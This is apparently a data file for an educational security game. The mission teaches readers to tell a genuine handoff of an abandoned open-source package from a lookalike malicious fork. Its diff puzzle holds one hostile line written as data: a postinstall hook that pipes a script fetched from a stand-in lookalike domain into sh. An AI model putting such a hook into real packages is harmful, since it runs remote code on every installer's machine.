import type { Mission } from '../types.js';

export const M08: Mission = {
	n: 8,
	id: 'maintainer-of-one',
	title: 'Maintainer of One',
	problem: 'Abandoned open source package and a suspicious fork',
	floors: ['2', '4', 'out'],
	brief: {
		what: "pathwise is a tiny package that payments-api, web and infra can't run without, and it hadn't changed since 2023. This week a new maintainer published 3.0.0, and a lookalike fork called pathwise-next appeared, calling itself the maintained version.",
		objective: 'Work out which change Halyard can trust, keep builds on known-good code, and talk to the maintainer.',
		lines: [
			"This one's about code nobody here wrote. pathwise is a few dozen lines of path handling, and three of our repos depend on it.",
			'In one week it got a new maintainer, a new major release and a fork that says it is the real thing. Any one of those can be fine. All three at once deserves a look.',
			'Start with Sam on Engineering. Lena Park, the maintainer, works from the café across the street most mornings. Ask, don\'t accuse.'
		]
	},
	hotspots: [
		{
			floor: '2',
			spot: 'monitors',
			label: "Sam's monitors",
			clue: {
				id: 'commits',
				title: 'pathwise commit history',
				gist: 'Nothing since 2023, then pw-maint commits and releases 3.0.0.',
				doc: {
					type: 'log',
					source: 'lpark/pathwise · commit history',
					head: ['Date', 'Author', 'Commit'],
					rows: [
						['2023-01-14', 'lpark', 'Release 2.4.1: Windows separators'],
						['2026-05-20', 'pw-maint', 'Add TypeScript types'],
						['2026-09-02', 'pw-maint', 'ESM build'],
						['2026-10-30', 'pw-maint', 'Release 3.0.0']
					],
					mark: [1, 2, 3]
				}
			}
		},
		{
			floor: '2',
			spot: 'npc',
			npc: 'sam',
			label: 'Sam Lin',
			lines: [
				"pathwise is the kind of package you forget you have. It's in payments-api, web and infra.",
				"The bot opened a bump to 3.0.0, the first release in years. Tests pass, but nobody's read it yet.",
				'Someone in the comments says we should switch to a fork instead. That is a lot of confidence from an account made last week.'
			],
			clue: {
				id: 'update-pr',
				title: 'PR #1182: bump pathwise',
				gist: 'Bot wants pathwise 3.0.0 in three repos. Unreviewed. A comment pushes the fork.',
				doc: {
					type: 'ticket',
					id: 'PR #1182',
					title: 'Bump pathwise from 2.4.1 to 3.0.0',
					fields: [
						['Opened by', 'dependency bot'],
						['Used in', 'payments-api, web, infra'],
						['Checks', 'All passing'],
						['Reviews', 'None yet']
					],
					body: 'Comment from @next-helper: "pathwise is unmaintained. Switch to pathwise-next, it\'s the maintained fork."'
				}
			}
		},
		{
			floor: '2',
			spot: 'npc',
			npc: 'devi',
			label: 'Devi Rao',
			lines: [
				"I saw the comment on Sam's PR and looked up pathwise-next. It says it's the maintained version.",
				"It's four days old and already on its third release. I didn't install it. I wanted to ask first."
			],
			clue: {
				id: 'fork-listing',
				title: 'Registry listing: pathwise-next',
				gist: 'Four days old, new publisher, runs an install script.',
				doc: {
					type: 'doc',
					title: 'Package registry · pathwise-next',
					lines: [
						'"Drop-in, maintained fork of pathwise"',
						'Published: 4 days ago',
						'Versions: 1.0.0, 1.0.1, 1.0.2',
						'Publisher: next-helper (joined 9 days ago)',
						'Install script: yes'
					],
					mark: [3, 4]
				}
			}
		},
		{
			floor: '2',
			spot: 'whiteboard',
			label: 'Whiteboard',
			clue: {
				id: 'one-maintainer',
				title: 'Whiteboard tally',
				gist: '312 of payments-api\'s packages have a single maintainer.',
				bonus: true,
				doc: { type: 'note', text: 'payments-api: 1,240 packages. 312 with ONE maintainer. Who helps them?? — Sam' }
			}
		},
		{
			floor: '2',
			spot: 'bin',
			label: 'Recycling bin',
			clue: {
				id: 'deprecation-notice',
				title: 'Registry notice: pathwise',
				gist: 'A printed registry notice marks pathwise as deprecated.',
				dead: true,
				ruledOut: 'The notice is about pathwise 1.x, retired in 2022. Halyard has been on 2.4.1 ever since.',
				doc: {
					type: 'email',
					from: 'Package registry',
					to: 'eng-deps@halyardsystems.example',
					subject: 'Deprecated: pathwise@1.x',
					date: 'Jun 9, 2022',
					body: 'The maintainer of pathwise has marked versions 1.0.0 to 1.9.3 as deprecated.\n\nMessage from the maintainer: "Please move to 2.x. 1.x gets no more fixes."'
				}
			}
		},
		{
			floor: '2',
			spot: 'kitchen',
			label: 'Kitchenette',
			clue: {
				id: 'welcome-note',
				title: 'Note on the fridge',
				gist: 'A handwritten note welcomes a new maintainer starting this week.',
				dead: true,
				ruledOut: "It welcomes Priya as the new maintainer of Halyard's own ui-kit repo. It has nothing to do with pathwise.",
				doc: { type: 'note', text: 'Welcome our NEW MAINTAINER, Priya!! She takes over the ui-kit repo Monday. Cake at 3 — Design team' }
			}
		},
		{
			floor: '4',
			spot: 'dns',
			label: 'DNS log console',
			clue: {
				id: 'fork-dns',
				title: 'Sandbox DNS: pathwise-next',
				gist: 'On install, pathwise-next fetches a script from pathwise-cdn.example.',
				tool: 'log-lens',
				doc: {
					type: 'log',
					source: 'Sandbox · install pathwise-next@1.0.2',
					head: ['Time', 'Process', 'Lookup', 'Result'],
					rows: [
						['10:02:11', 'install', 'registry mirror', 'OK'],
						['10:02:14', 'postinstall', 'pathwise-cdn.example', 'Resolved'],
						['10:02:15', 'postinstall', 'pathwise-cdn.example/i', 'Script fetched'],
						['10:02:16', 'sh', 'pathwise-cdn.example', 'Second request']
					],
					mark: [1, 2, 3]
				}
			}
		},
		{
			floor: '4',
			spot: 'npc',
			npc: 'theo',
			label: 'Theo Brandt',
			lines: [
				"I installed both in the sandbox. One of them reaches out on install, and it isn't the one with Lena's name on it.",
				"3.0.0 checks out against its tagged source. That doesn't make it reviewed, just honest about what it is."
			],
			clue: {
				id: 'release-check',
				title: 'Signature check: pathwise 3.0.0',
				gist: '3.0.0 matches its tagged source. No install script, no network calls.',
				tool: 'signature-checker',
				doc: {
					type: 'doc',
					title: 'Signature Checker · pathwise 3.0.0',
					lines: [
						'Tarball matches tag v3.0.0 in lpark/pathwise',
						'Published by: pw-maint (maintainer)',
						'Install script: none',
						'Network calls in sandbox: none',
						'Changes: ESM build, TypeScript types'
					],
					mark: [0, 2]
				}
			}
		},
		{
			floor: '4',
			spot: 'feed',
			label: 'Threat feed',
			clue: {
				id: 'fork-pattern',
				title: 'Threat feed note',
				gist: 'Lookalike "maintained forks" show up when a project changes hands.',
				bonus: true,
				doc: {
					type: 'doc',
					title: 'Threat feed · Pattern note',
					lines: [
						'Forks posing as the "maintained" version',
						'Appear when a quiet project changes hands',
						'Promoted in comments on update PRs',
						'Check: who publishes, and the install script'
					]
				}
			}
		},
		{
			floor: '4',
			spot: 'bin',
			label: 'Recycling bin',
			clue: {
				id: 'docs-dns',
				title: 'DNS printout: pathwise.example',
				gist: 'Three developer laptops looked up a pathwise domain this week.',
				dead: true,
				ruledOut: "pathwise.example is the project's own documentation site. Developers were reading the 3.0.0 changelog.",
				doc: {
					type: 'log',
					source: 'DNS · developer laptops · this week',
					head: ['Time', 'Laptop', 'Lookup', 'Result'],
					rows: [
						['Wed 14:02', 'HAL-0412', 'pathwise.example', 'OK'],
						['Wed 14:05', 'HAL-0388', 'pathwise.example', 'OK'],
						['Thu 09:31', 'HAL-0457', 'pathwise.example/changelog', 'OK']
					],
					mark: [0, 1, 2]
				}
			}
		},
		{
			floor: 'out',
			spot: 'laptop',
			label: "Lena's laptop",
			clue: {
				id: 'handoff',
				title: 'Issue #214: co-maintainer',
				gist: 'Lena asked for help in March and gave pw-maint publish rights in May.',
				doc: {
					type: 'chat',
					channel: 'lpark/pathwise · Issue #214',
					msgs: [
						{ who: 'lpark', t: 'Mar 2', text: "I can't keep up with pathwise alone. Looking for a co-maintainer who knows the code." },
						{ who: 'pw-maint', t: 'Mar 3', text: "I've sent 40 PRs over two years. Happy to help with triage and releases." },
						{ who: 'lpark', t: 'May 18', text: 'Added @pw-maint as maintainer with publish rights. Thank you.' },
						{ who: 'pw-maint', t: 'Oct 30', text: '3.0.0 is out: ESM build and types. No runtime changes.' }
					]
				}
			}
		},
		{
			floor: 'out',
			spot: 'npc',
			npc: 'lena',
			label: 'Lena Park',
			lines: [
				'Thanks for coming to me first. Most people just open an issue titled "is this dead?"',
				"pw-maint has fixed half the bugs in pathwise for two years. I gave them publish rights because I didn't have the evenings anymore.",
				"pathwise-next isn't mine. I've never heard of whoever runs it."
			],
			clue: {
				id: 'lena-msg',
				title: 'Message from Lena Park',
				gist: 'Lena vouches for pw-maint. pathwise-next has nothing to do with her.',
				doc: {
					type: 'email',
					from: 'Lena Park',
					to: 'Supply Chain Response, Halyard',
					subject: 'Re: pathwise 3.0.0 and pathwise-next',
					date: 'Fri · 11:20',
					body: "pw-maint is real and has my blessing. We went through 3.0.0's changes together.\n\npathwise-next isn't affiliated with me or the project. I've asked the registry to look at it.\n\nIf Halyard can spare someone to review releases now and then, I'd gladly take the help."
				}
			}
		},
		{
			floor: 'out',
			spot: 'board',
			label: 'Noticeboard',
			clue: {
				id: 'maintainer-flyer',
				title: 'Café flyer',
				gist: 'A flyer by the door asks for a new maintainer for a small package.',
				dead: true,
				ruledOut: "It's for tinyqueue, a small job queue Halyard doesn't use anywhere.",
				doc: {
					type: 'note',
					text: 'MAINTAINER WANTED. tinyqueue: 40 lines, 2M downloads a week, 1 tired person. Coffee on me. — @mtorres'
				}
			}
		}
	],
	links: [
		{ a: 'commits', b: 'update-pr', why: 'The bot wants Halyard on 3.0.0, the first release in years, from a new maintainer.' },
		{ a: 'commits', b: 'handoff', why: "pw-maint's commits follow Lena's handoff. The new maintainer is real." },
		{ a: 'handoff', b: 'lena-msg', why: 'Lena confirms she gave pw-maint publish rights, and never pathwise-next.' },
		{ a: 'fork-listing', b: 'fork-dns', why: 'The "maintained fork" fetches and runs a script from a lookalike domain on install.' },
		{ a: 'release-check', b: 'update-pr', why: '3.0.0 matches its tagged source, so the update is what it says it is. It still gets a review.' },
		{ a: 'lena-msg', b: 'fork-listing', why: 'The fork claims to be official. The maintainer says it is not.' }
	],
	contain: {
		kind: 'diff',
		title: 'Fork or Fake',
		prompt: "Compare pathwise with pathwise-next. Most of the differences are what any fork changes. Click the one that matters.",
		left: 'pathwise 2.4.1',
		right: 'pathwise-next 1.0.2',
		lines: [
			{ a: '"name": "pathwise",', b: '"name": "pathwise-next",', why: 'A fork gets a new name. Expected, and not the change that matters.' },
			{ a: '"version": "2.4.1",', b: '"version": "1.0.2",', why: 'A fork starts its own version numbers. Harmless.' },
			{ a: '"description": "Path utils",', b: '"description": "Path utils, maintained",', why: 'A claim in a description is marketing, not code.' },
			{ a: '"main": "index.js",', b: '"main": "index.js",' },
			{ a: '"license": "MIT",', b: '"license": "MIT",' },
			{ a: '"scripts": {', b: '"scripts": {' },
			{ a: '  "test": "node test.js"', b: '  "test": "node test.js",', why: 'A trailing comma for the next line. Nothing runs from it.' },
			{
				a: '',
				b: '  "postinstall": "curl pathwise-cdn.example/i|sh"',
				key: true,
				why: 'On every install it downloads a script from a lookalike domain and runs it. This is the change that matters.'
			},
			{ a: '},', b: '},' },
			{ a: '"repository": "lpark/pathwise",', b: '"repository": "pathwise-next/pathwise",', why: "It points at the fork's own repository. Normal for a fork." },
			{ a: '"files": ["index.js"],', b: '"files": ["index.js", "lib/"],', why: 'An extra folder of source. Worth a read, but nothing in it runs on install.' },
			{ a: '"engines": { "node": ">=14" }', b: '"engines": { "node": ">=18" }', why: 'Raising the minimum Node version is routine housekeeping.' }
		]
	},
	debrief: {
		happened: [
			{
				text: "Lena handed pathwise to pw-maint, who released 3.0.0. Separately, a stranger's lookalike fork posed as the maintained version and runs a remote script on install.",
				good: true,
				why: 'Right. The new release was a real handoff. The fork was the risk.'
			},
			{
				text: 'pw-maint took pathwise over from Lena without permission.',
				good: false,
				why: 'The handoff thread and Lena herself say she gave pw-maint publish rights. The danger was the fork.'
			},
			{
				text: 'Lena abandoned pathwise, so the fork is her fault.',
				good: false,
				why: 'One person kept a package half the internet uses working for years. Asking for help was the responsible thing to do.'
			}
		],
		inform: {
			who: ['lena', 'sam', 'theo'],
			why: 'Lena should hear about the fork from us directly, Sam owns the update PR, and Theo is watching the fork and its domain.'
		},
		changes: [
			{
				text: 'Pin pathwise 2.4.1, review 3.0.0 in a sandbox before taking it, and keep talking to Lena and pw-maint.',
				good: true,
				why: 'Builds stay on known-good code, and Halyard stays on the real project.'
			},
			{ text: "Switch to pathwise-next, since it says it's maintained.", good: false, why: "A claim in a README isn't a maintainer. The fork runs a remote script on install." },
			{
				text: 'Rip pathwise out and rewrite it ourselves.',
				good: false,
				why: 'That swaps a small, well-tested package for new code nobody has reviewed, and slows every team that uses it.'
			}
		]
	},
	review: {
		summary:
			'Lena Park gave publish rights for pathwise to pw-maint, a long-time contributor, and 3.0.0 followed. Days later a lookalike fork, pathwise-next, appeared calling itself the maintained version. Its install script fetched and ran a script from a lookalike domain. Halyard pinned 2.4.1, is reviewing 3.0.0 in a sandbox, and talked to Lena directly.',
		well: ['Devi asked about the fork before installing it.', "3.0.0 matched its tagged source, so the real update could be reviewed with confidence."],
		change: [
			'Releases from a new maintainer wait for a sandbox review.',
			'Packages with a single maintainer are flagged in the dependency list.',
			'Halyard sponsors pathwise and offers Lena a release reviewer.'
		],
		takeaway: 'Open source maintainers write code everyone depends on and get the least help securing it.'
	},
	unlocks: [{ kind: 'guide', card: 'didnt-write' }],
	guide: 'didnt-write',
	bonusCard: {
		id: 'bus-factor',
		title: 'Bus factor',
		body: "A project's bus factor is how many people would have to step away before it stalls. Many of the packages under every application have a bus factor of one.",
		lookup: 'Bus factor in open source projects.'
	}
};
